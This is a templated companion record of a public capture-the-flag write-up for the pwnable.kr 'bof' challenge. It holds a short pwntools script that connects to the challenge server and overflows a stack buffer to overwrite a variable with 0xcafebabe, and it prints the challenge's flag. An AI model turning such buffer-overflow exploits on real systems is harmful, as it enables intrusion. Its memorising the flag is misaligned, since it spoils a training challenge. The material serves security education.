# pwnable kr

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3ACCC206792DE86`
> Repository: jesusgavancho/obsidian
> Original path: labs/pwn/pwnable-kr.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/pwn/pwnable-kr.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for pwnable kr.

## Concept

Reproduce the documented solution for pwnable kr and recover the flag.

## Objective

Reproduce the documented solution for pwnable kr and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- bof

## Tools

python, pwntools, gdb, file

## Phases

### analysis: bof

Flag: daddy, I just pwned a buFFer :)

```python
from pwn import *

# io = gdb.debug('./bof.1', 'b*func+40')
# io = process('./bof.1')
io = remote('pwnable.kr', 9000)

io.sendline(cyclic(52)+p32(0xcafebabe))
io.interactive()
```

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `labs/pwn/pwnable-kr.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/pwn/pwnable-kr.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
